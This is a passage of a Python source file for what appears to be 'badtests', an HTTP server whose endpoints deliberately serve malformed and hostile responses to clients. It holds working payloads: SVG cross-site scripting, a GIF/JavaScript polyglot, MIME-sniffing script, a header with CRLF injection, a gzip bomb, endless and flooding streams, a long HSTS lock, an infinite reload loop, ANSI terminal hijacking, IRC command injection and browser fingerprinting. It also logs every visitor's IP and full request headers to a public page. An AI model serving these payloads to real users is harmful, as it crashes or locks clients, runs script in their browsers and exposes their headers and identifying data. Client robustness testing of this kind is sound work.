add('Canvas Hash',cv.toDataURL().slice(0,80)+'...');}catch(e){add('Canvas','Error: '+e);}
try{let c=document.createElement('canvas'),g=c.getContext('webgl')||c.getContext('experimental-webgl');
if(g){add('WebGL Vendor',g.getParameter(g.VENDOR));
add('WebGL Renderer',g.getParameter(g.RENDERER));
let d=g.getExtension('WEBGL_debug_renderer_info');
if(d){add('GPU Vendor',g.getParameter(d.UNMASKED_VENDOR_WEBGL));
add('GPU Renderer',g.getParameter(d.UNMASKED_RENDERER_WEBGL));}
add('WebGL Version',g.getParameter(g.VERSION));
add('Shading Language',g.getParameter(g.SHADING_LANGUAGE_VERSION));
add('Max Texture Size',g.getParameter(g.MAX_TEXTURE_SIZE));
}}catch(e){add('WebGL','Error: '+e);}
try{let actx=new(window.AudioContext||window.webkitAudioContext)();
add('Audio Sample Rate',actx.sampleRate);
add('Audio State',actx.state);actx.close();}catch(e){add('Audio','Error: '+e);}
add('Local Storage',typeof localStorage!=='undefined');
add('Session Storage',typeof sessionStorage!=='undefined');
add('IndexedDB',typeof indexedDB!=='undefined');
add('ServiceWorker','serviceWorker' in navigator);
add('WebRTC',typeof RTCPeerConnection!=='undefined');
let plugins=[];for(let i=0;i<navigator.plugins.length;i++)plugins.push(navigator.plugins[i].name);
add('Plugins',plugins.join(', ')||'None');
add('MIME Types',navigator.mimeTypes.length);
</script></body></html>'''

LOGS_STYLE = '''<!DOCTYPE html><html><head><meta charset="utf-8">
<title>☠ badtests — visitor logs</title>
<style>
*{{margin:0;padding:0;box-sizing:border-box}}
body{{background:#0d1117;color:#c9d1d9;font-family:monospace;font-size:13px;padding:20px 40px}}
h1{{color:#f85149;margin-bottom:4px}}
.sub{{color:#484f58;margin-bottom:20px;font-size:12px}}
table{{border-collapse:collapse;width:100%}}
th{{text-align:left;color:#58a6ff;padding:8px;border-bottom:2px solid #30363d;position:sticky;top:0;background:#0d1117}}
td{{padding:6px 8px;border-bottom:1px solid #161b22;max-width:400px;overflow:hidden;text-overflow:ellipsis;white-space:nowrap}}
tr:hover td{{background:#161b22}}
.ip{{color:#7ee787}}.path{{color:#d2a8ff}}.method{{color:#d29922}}.time{{color:#484f58}}
details{{cursor:pointer}}
details pre{{background:#161b22;padding:8px;margin-top:4px;border-radius:4px;white-space:pre-wrap;max-height:200px;overflow:auto}}
</style></head><body>
<h1>☠ visitor logs</h1>
<p class="sub">Recording all requests. {count} entries so far. <a href="/logs" style="color:#58a6ff">Refresh</a> | <a href="/" style="color:#58a6ff">Home</a></p>
<table><tr><th>Time</th><th>IP</th><th>Method</th><th>Path</th><th>User-Agent</th><th>Headers</th></tr>
{rows}
</table></body></html>'''

# --- MIME sniff test page (wraps the payload endpoint) ---
MIME_SNIFF_PAGE = b'''<!DOCTYPE html><html><head><title>MIME Sniff Test</title></head><body>
<h1>MIME Sniffing Test</h1>
<p>This page includes a &lt;script&gt; tag pointing to <code>/net-mime-sniff?payload=1</code>,
which serves JavaScript with <code>Content-Type: image/jpeg</code>.</p>
<p>If your browser MIME-sniffs, the JS will execute and you'll see an alert.</p>
<p id="result" style="font-size:24px;color:red"></p>
<script src="/net-mime-sniff?payload=1"></script>
</body></html>'''


class Handler(http.server.BaseHTTPRequestHandler):
    _index = build_index()
    _routes = {t[0]: t for t in TESTS}

    def _get_client_ip(self):
        '''Get real client IP from reverse proxy headers, fallback to socket address.'''
        return (self.headers.get('X-Real-IP')
                or (self.headers.get('X-Forwarded-For', '').split(',')[0].strip())
                or self.client_address[0])

    def do_GET(self):
        p = self.path.split('?')[0]
        self._log_visit()
        if p == '/':
            self._r(200, {'Content-Type': 'text/html; charset=utf-8'}, self._index)
        elif p == '/logs':
            self._serve_logs()
        elif p == '/sw.js':
            self._r(200, {'Content-Type': 'application/javascript', 'Service-Worker-Allowed': '/'}, SW_JS)
        elif p == '/img-bait-view':
            self._r(200, {'Content-Type': 'image/svg+xml'}, SAFE_SVG)
        elif p == '/img-bait-download':
            self._r(200, {'Content-Type': 'image/svg+xml', 'Content-Disposition': 'attachment; filename="totally_safe.svg"'}, EVIL_SVG)
        elif p in self._routes:
            self._dispatch(p)
        else:
            self._r(404, {'Content-Type': 'text/plain'}, b'not found')

    do_POST = do_HEAD = do_PUT = do_DELETE = do_GET

    def _log_visit(self):
        headers = {}
        for k in self.headers:
            headers[k] = self.headers[k]
        entry = {
            'time': time.strftime('%Y-%m-%d %H:%M:%S'),
            'ip': self._get_client_ip(),
            'method': self.command,
            'path': self.path,
            'ua': self.headers.get('User-Agent', ''),
            'headers': headers,
        }
        with LOG_LOCK:
            VISITOR_LOG.append(entry)

    def _serve_logs(self):
        with LOG_LOCK:
            entries = list(reversed(VISITOR_LOG))
        rows = ''
        for e in entries[:500]:
            hdrs_str = '\n'.join(f'{k}: {v}' for k, v in e['headers'].items())
            rows += f'''<tr>
<td class="time">{html.escape(e['time'])}</td>
<td class="ip">{html.escape(e['ip'])}</td>
<td class="method">{html.escape(e['method'])}</td>
<td class="path">{html.escape(e['path'])}</td>
<td>{html.escape(e['ua'][:80])}</td>
<td><details><summary>{len(e['headers'])} headers</summary><pre>{html.escape(hdrs_str)}</pre></details></td>
</tr>'''
        page = LOGS_STYLE.format(count=len(VISITOR_LOG), rows=rows).encode()
        self._r(200, {'Content-Type': 'text/html; charset=utf-8'}, page)

    def _dispatch(self, path):
        try:
            self._dispatch_inner(path)
        except Exception as e:
            try:
                self.wfile.write(b'HTTP/1.1 500 Internal Server Error\r\nContent-Length: 3\r\n\r\nerr')
                self.wfile.flush()
            except:
                pass

    def _dispatch_inner(self, path):
        p = path
        # --- Content-Length abuses ---
        if p == '/cl-word':       self._r(200, {'Content-Length': 'banana'}, b'hello')
        elif p == '/cl-empty':    self._r(200, {'Content-Length': ''}, b'hello')
        elif p == '/cl-negative': self._r(200, {'Content-Length': '-99999999999999999'}, b'hello')
        elif p == '/cl-huge':     self._r(200, {'Content-Length': '99999999999999999'}, b'tiny')
        elif p == '/cl-zero':     self._r(200, {'Content-Length': '0'}, b'surprise!')
        elif p == '/cl-float':    self._r(200, {'Content-Length': '3.14159'}, b'hello')
        elif p == '/cl-hex':      self._r(200, {'Content-Length': '0xDEAD'}, b'hello')
        elif p == '/cl-null':     self._r(200, {'Content-Length': '5\x00'}, b'hello')
        elif p == '/cl-negative-one': self._r(200, {'Content-Length': '-1'}, b'hello')
        elif p == '/cl-nan':      self._r(200, {'Content-Length': 'NaN'}, b'hello')
        elif p == '/cl-inf':      self._r(200, {'Content-Length': 'Infinity'}, b'hello')
        elif p == '/cl-mismatch': self._r(200, {'Content-Length': '1'}, b'this is way more than one byte')
        # --- Content-Type abuses ---
        elif p == '/ct-garbage':  self._r(200, {'Content-Type': ''.join(random.choices(string.printable, k=200))}, b'hello')
        elif p == '/ct-multi':    self._r(200, {'Content-Type': 'text/html, application/json, image/png, text/xml, application/octet-stream'}, b'what am i?')
        elif p == '/ct-empty':    self._r(200, {'Content-Type': ''}, b'hello')
        elif p == '/ct-null':     self._r(200, {'Content-Type': 'text/\x00html'}, b'hello')
        elif p == '/ct-emoji':    self._raw('HTTP/1.1 200 OK\r\nContent-Type: 💀/🔥\r\nContent-Length: 5\r\n\r\nhello'.encode())
        elif p == '/ct-mega':     self._r(200, {'Content-Type': 'text/' + 'A'*10000}, b'hello')
        elif p == '/ct-crlf':     self._r(200, {'Content-Type': 'text/html\r\nX-Injected: true'}, b'hello')
        elif p == '/ct-semicolon':self._r(200, {'Content-Type': 'text/html' + ';charset=utf-8'*50}, b'hello')
        # --- Status code abuses ---
        elif p == '/status-neg':  self._raw(b'HTTP/1.1 -1 BROKEN\r\nContent-Length: 5\r\n\r\nhello')
        elif p == '/status-zero': self._raw(b'HTTP/1.1 0 NOTHING\r\nContent-Length: 5\r\n\r\nhello')
        elif p == '/status-999':  self._r(999, {}, b'hello')
        elif p == '/status-huge': self._raw(b'HTTP/1.1 99999 WAY TOO BIG\r\nContent-Length: 5\r\n\r\nhello')
        elif p == '/status-word': self._raw(b'HTTP/1.1 BANANA OK\r\nContent-Length: 5\r\n\r\nhello')
        # --- Header abuses ---
        elif p == '/hdr-mega-name':  self._r(200, {'X-'+'A'*65536: 'val'}, b'hello')
        elif p == '/hdr-mega-val':   self._r(200, {'X-Big': 'B'*1048576}, b'hello')
        elif p == '/hdr-1000':       self._r(200, {f'X-H{i}': str(i) for i in range(1000)}, b'hello')
        elif p == '/hdr-empty-name': self._raw(b'HTTP/1.1 200 OK\r\n: empty_name\r\nContent-Length: 5\r\n\r\nhello')
        elif p == '/hdr-no-colon':   self._raw(b'HTTP/1.1 200 OK\r\nBrokenHeaderNoColon\r\nContent-Length: 5\r\n\r\nhello')
        elif p == '/hdr-dup-cl':     self._raw(b'HTTP/1.1 200 OK\r\nContent-Length: 5\r\nContent-Length: 999\r\n\r\nhello')
        elif p == '/hdr-null':       self._raw(b'HTTP/1.1 200 OK\r\nX-\x00Evil: \x00val\x00ue\r\nContent-Length: 5\r\n\r\nhello')
        elif p == '/hdr-newline':    self._raw(b'HTTP/1.1 200 OK\r\nX-Bad: line1\nline2\r\nContent-Length: 5\r\n\r\nhello')
        # --- Body abuses ---
        elif p == '/body-endless':   self._endless()
        elif p == '/body-none':      self._raw(b'HTTP/1.1 200 OK\r\nContent-Length: 5\r\n\r\n')
        elif p == '/body-binary':    self._r(200, {'Content-Type': 'text/html'}, bytes(random.getrandbits(8) for _ in range(4096)))
        # --- Transfer-Encoding abuses ---
        elif p == '/te-invalid':     self._r(200, {'Transfer-Encoding': 'banana'}, b'hello')
        elif p == '/te-double':      self._raw(b'HTTP/1.1 200 OK\r\nContent-Length: 5\r\nTransfer-Encoding: chunked\r\n\r\n5\r\nhello\r\n0\r\n\r\n')
        elif p == '/te-bad-chunk':   self._raw(b'HTTP/1.1 200 OK\r\nTransfer-Encoding: chunked\r\n\r\nZZZ\r\nhello\r\n0\r\n\r\n')
        # --- Protocol abuses ---
        elif p == '/proto-garbage':       self._raw(bytes(random.getrandbits(8) for _ in range(512)))
        elif p == '/proto-empty':         self._raw(b'')
        elif p == '/proto-half':          self._raw(b'HTTP/9.9 200 OK\r\nContent-Length: 5\r\n\r\nhello')
        elif p == '/proto-no-headers':    self._raw(b'HTTP/1.1 200 OK\r\n\r\nhello')
        elif p == '/proto-just-newlines': self._raw(b'\r\n\r\n\r\n\r\n\r\n')
        # --- Encoding abuses ---
        elif p == '/enc-utf16':      self._r(200, {'Content-Type': 'text/html; charset=utf-8'}, 'こんにちは'.encode('utf-16'))
        elif p == '/enc-gzip-lie':   self._r(200, {'Content-Encoding': 'gzip'}, b'this is definitely not gzipped')
        # --- Redirect abuses ---
        elif p == '/redir-self':     self._r(301, {'Location': '/redir-self'}, b'')
        elif p == '/redir-garbage':  self._raw(b'HTTP/1.1 301 Moved\r\nLocation: \x00\xff://\xf0\x9f\x92\x80:99999/../../etc/passwd\r\nContent-Length: 0\r\n\r\n')
        elif p == '/redir-chain':
            n = 0
            if '?' in self.path:
                try: n = int(self.path.split('n=')[1].split('&')[0])
                except: pass
            self._r(302, {'Location': f'/redir-chain?n={n+1}'}, f'Hop {n}'.encode())
        # --- Timing abuses ---
        elif p == '/slow-headers':   self._slow(b'HTTP/1.1 200 OK\r\nContent-Length: 5\r\n\r\nhello', 0.5)
        elif p == '/slow-body':      self._slow_body()
        # --- HTML/Content abuses ---
        elif p == '/html-utf16':
            page = '<html><head><title>UTF-16LE Encoded Page</title></head><body><h1>This entire page is UTF-16LE</h1><p>But the server never declared a charset. Good luck decoding!</p></body></html>'
            self._r(200, {'Content-Type': 'text/html'}, page.encode('utf-16-le'))
        elif p == '/html-long-title':
            t = 'A' * 1000
            self._r(200, {'Content-Type': 'text/html'}, f'<html><head><title>{t}</title></head><body><h1>{t}</h1></body></html>'.encode())
        elif p == '/html-multiline-title':
            self._r(200, {'Content-Type': 'text/html'}, b'<html><head><title>Line 1\nLine 2\nLine 3\nLine 4\nLine 5</title></head><body><h1>Check your tab title</h1></body></html>')
        elif p == '/html-irc-title':
            self._r(200, {'Content-Type': 'text/html'}, b'<html><head><title>Normal Title\r\nQUIT :Hacked by badtests\r\nPRIVMSG #channel :pwned</title></head><body><h1>IRC Injection via HTML title</h1></body></html>')
        elif p == '/html-unicode':
            chars = ''.join(chr(random.randint(0x1000, 0x3000)) for _ in range(500))
            self._r(200, {'Content-Type': 'text/html; charset=utf-8'}, f'<html><head><title>{chars}</title></head><body><h1>{chars}</h1></body></html>'.encode())
        elif p == '/html-meta-refresh':
            self._r(200, {'Content-Type': 'text/html'}, b'<!DOCTYPE html><html><head><meta http-equiv="refresh" content="0"><title>RELOADING FOREVER</title></head><body><h1>This page reloads every 0 seconds</h1><p>Your browser tab is now stuck in an infinite reload loop.</p></body></html>')
        # --- Terminal abuses ---
        elif p == '/ansi-chaos':
            a = '\033[2J\033[H'
            a += '\033]0;HACKED BY BADTESTS\007'
            a += '\033[?25l'
            for i in range(80):
                row = random.randint(1, 50)
                col = random.randint(1, 120)
                fg = random.randint(31, 37)
                style = random.choice(['1', '3', '4', '5', '7'])
                char = random.choice('☠💀🔥👾🐛⚡🎭🃏♠♣♥♦█▓▒░╔╗╚╝║═')
                a += f'\033[{row};{col}H\033[{style};{fg}m{char}\033[0m'
            a += '\033[10;20H\033[1;5;31m░▒▓█ YOUR TERMINAL IS MINE NOW █▓▒░\033[0m'
            a += '\033[12;20H\033[1;5;35m░▒▓█ RESISTANCE IS FUTILE      █▓▒░\033[0m'
            a += '\033[14;20H\033[1;5;32m░▒▓█ CURLING WAS A MISTAKE     █▓▒░\033[0m'
            a += '\033[16;20H\033[1;33m'
            for i in range(10):
                a += f'\033[{16+i};10H'
                a += ''.join(f'\033[{random.randint(31,37)}m{chr(random.randint(0x2580,0x259F))}' for _ in range(60))
            a += '\033[0m'
            a += '\033[28;1H\033[?5h'  # reverse video (flash screen)
            a += '\033[28;1H\033[?5l'  # normal video
            a += f'\033[?25h\033[50;1H'
            self._r(200, {'Content-Type': 'text/plain'}, a.encode())
        # --- JavaScript browser abuses ---
        elif p == '/js-alert':        self._r(200, {'Content-Type': 'text/html'}, JS_ALERT)
        elif p == '/js-history':      self._r(200, {'Content-Type': 'text/html'}, JS_HISTORY)
        elif p == '/js-download':     self._r(200, {'Content-Type': 'text/html'}, JS_DOWNLOAD)
        elif p == '/js-clipboard':    self._r(200, {'Content-Type': 'text/html'}, JS_CLIPBOARD)
        elif p == '/js-forkbomb':     self._r(200, {'Content-Type': 'text/html'}, JS_FORKBOMB)
        elif p == '/js-webgl':        self._r(200, {'Content-Type': 'text/html'}, JS_WEBGL)
        elif p == '/js-audio':        self._r(200, {'Content-Type': 'text/html'}, JS_AUDIO)
        elif p == '/js-popup':        self._r(200, {'Content-Type': 'text/html'}, JS_POPUP)
        elif p == '/js-cookie':       self._r(200, {'Content-Type': 'text/html'}, JS_COOKIE)
        elif p == '/js-beforeunload': self._r(200, {'Content-Type': 'text/html'}, JS_BEFOREUNLOAD)
        elif p == '/js-tabbomb':     self._r(200, {'Content-Type': 'text/html'}, JS_TABBOMB)
        elif p == '/js-serviceworker':self._r(200, {'Content-Type': 'text/html'}, JS_SERVICEWORKER)
        # --- Image/File abuses ---
        elif p == '/img-bait':
            self._r(200, {'Content-Type': 'text/html'}, b'''<!DOCTYPE html><html><head><title>Image bait-and-switch</title></head><body style="background:#0d1117;color:#c9d1d9;font-family:monospace;padding:40px">
<h1>Image Bait-and-Switch</h1>
<p>The image below shows "SAFE" in green. But the download link gives you a DIFFERENT image.</p>
<br><img src="/img-bait-view" style="border:2px solid #30363d;border-radius:8px">
<br><br><a href="/img-bait-download" download="totally_safe.svg" style="color:#58a6ff;font-size:18px">Download this image</a>
<p style="color:#484f58;margin-top:20px">Hint: the downloaded file says something different...</p>
</body></html>''')
        elif p == '/img-svg-xss':
            svg = b'''<svg xmlns="http://www.w3.org/2000/svg" width="400" height="200">
<rect width="400" height="200" fill="#1a1a2e" rx="8"/>
<text x="200" y="80" fill="#e6edf3" font-size="20" font-family="monospace" text-anchor="middle">I look like an innocent image...</text>
<text x="200" y="130" fill="#f85149" font-size="16" font-family="monospace" text-anchor="middle">but I contain JavaScript</text>
<script type="text/javascript">
alert('XSS executed from SVG image!');
document.querySelector('text:last-of-type').textContent = 'JS EXECUTED SUCCESSFULLY';
</script>
</svg>'''
            self._r(200, {'Content-Type': 'image/svg+xml'}, svg)
        elif p == '/img-polyglot':
            # GIF89a header that's also parseable as JS when loaded via <script>
            # GIF89a= is valid JS (assigns undefined to GIF89a), then we add our payload
            polyglot = b'GIF89a/*\x00\x01\x00\x01\x00\x80\x00\x00\xff\xff\xff\x00\x00\x00,\x00\x00\x00\x00\x01\x00\x01\x00\x00\x02\x02D\x01\x00;*/=0;document.write("<h1 style=color:red>GIF/JS POLYGLOT EXECUTED</h1><p>This file is simultaneously a valid GIF image and valid JavaScript.</p>");'
            self._r(200, {'Content-Type': 'image/gif'}, polyglot)
        # --- Network abuses ---
        elif p == '/net-gzip-bomb':
            self._r(200, {'Content-Type': 'application/octet-stream', 'Content-Encoding': 'gzip', 'Content-Length': str(len(GZIP_BOMB))}, GZIP_BOMB)
        elif p == '/net-event-flood':
            self._event_flood()
        elif p == '/net-mime-sniff':
            if '?payload=1' in self.path:
                self._r(200, {'Content-Type': 'image/jpeg'}, b'document.getElementById("result").textContent="MIME SNIFFING BYPASSED! JS executed despite image/jpeg Content-Type";alert("MIME sniffing attack succeeded! JS ran despite Content-Type: image/jpeg")')
            else:
                self._r(200, {'Content-Type': 'text/html'}, MIME_SNIFF_PAGE)
        elif p == '/net-cache-poison':
            self._r(200, {
                'Content-Type': 'text/html',
                'Cache-Control': 'no-cache, max-age=999999, must-revalidate, public, private, no-store, immutable',
                'Expires': 'Thu, 01 Jan 1970 00:00:00 GMT',
                'Pragma': 'no-cache',
                'Last-Modified': 'Sun, 01 Jan 2090 00:00:00 GMT',
                'ETag': '"*"',
                'Vary': '*',
                'Age': '999999999',
            }, b'<html><body><h1>Which cache directive wins?</h1><p>Every cache header contradicts every other. Good luck, proxy.</p><p>no-cache + max-age=999999 + must-revalidate + public + private + no-store + immutable</p><p>Expires in the past, Last-Modified in the future, Age is 31 years, Vary is wildcard, ETag is *</p></body></html>')
        elif p == '/net-hsts-bomb':
            self._r(200, {
                'Content-Type': 'text/html',
                'Strict-Transport-Security': 'max-age=999999999; includeSubDomains; preload',
            }, b'<html><body><h1>HSTS Bomb</h1><p>Your browser now thinks this site requires HTTPS for 31 years.</p><p>This header also applies to ALL subdomains and requests preload list inclusion.</p><p>To undo in Chrome: chrome://net-internals/#hsts</p></body></html>')
        # --- Misc ---
        elif p == '/misc-ipv4':
            ip = self._get_client_ip()
            body = f'<html><head><title>Your IP: {ip}</title></head><body style="background:#0d1117;color:#c9d1d9;font-family:monospace;padding:40px"><h1 style="color:#7ee787">{ip}</h1></body></html>'
            self._r(200, {'Content-Type': 'text/html'}, body.encode())
        elif p == '/misc-ipv6':
            ip = self._get_client_ip()
            body = f'<html><head><title>Your IP: {ip}</title></head><body style="background:#0d1117;color:#c9d1d9;font-family:monospace;padding:40px"><h1 style="color:#7ee787">{ip}</h1><p>For true IPv6, connect to [::1]:{PORT}</p></body></html>'
            self._r(200, {'Content-Type': 'text/html'}, body.encode())
        elif p == '/fingerprint':
            self._r(200, {'Content-Type': 'text/html; charset=utf-8'}, FINGERPRINT_HTML)

    def _r(self, code, headers, body):
        self.send_response(code)
        for k, v in headers.items():
            self.send_header(k, v)
        self.end_headers()
        self.wfile.write(body)

    def _raw(self, data):
        self.wfile.write(data)
        self.wfile.flush()

    def _endless(self):
        self.send_response(200)
        self.send_header('Content-Type', 'application/octet-stream')
        self.end_headers()
        try:
            while True:
                self.wfile.write(b'A' * 1024)
                self.wfile.flush()
                time.sleep(1)
        except:
            pass

    def _slow(self, data, delay):
        try:
            for b in data:
                self.wfile.write(bytes([b]))
                self.wfile.flush()
                time.sleep(delay)
        except:
            pass

    def _slow_body(self):
        self.send_response(200)
        self.send_header('Content-Length', '26')
        self.send_header('Content-Type', 'text/plain')
        self.end_headers()
        try:
            for c in b'abcdefghijklmnopqrstuvwxyz':
                self.wfile.write(bytes([c]))
                self.wfile.flush()
                time.sleep(1)
        except:
            pass

    def _event_flood(self):
        self.send_response(200)
        self.send_header('Content-Type', 'text/event-stream')
        self.send_header('Cache-Control', 'no-cache')
        self.send_header('Connection', 'keep-alive')
        self.end_headers()
        try:
            i = 0
            while True:
                self.wfile.write(f'id: {i}\nevent: flood\ndata: {{"seq":{i},"time":{time.time()},"garbage":"{"X"*1000}"}}\n\n'.encode())
                self.wfile.flush()
                i += 1
        except:
            pass

    def log_request(self, *a):
        pass

    def log_message(self, fmt, *a):
        print(f'\033[90m{self.address_string()}\033[0m {fmt % a}')


class ThreadedServer(socketserver.ThreadingMixIn, socketserver.TCPServer):
    allow_reuse_address = True
    daemon_threads = True

with ThreadedServer(('', PORT), Handler) as s:
    print(f'\033[1;31m☠ badtests running on http://0.0.0.0:{PORT}\033[0m')
    print(f'\033[90mOpen http://localhost:{PORT}/ in your browser\033[0m')
    print(f'\033[90m{len(TESTS)} test endpoints + /logs\033[0m')
    s.serve_forever()
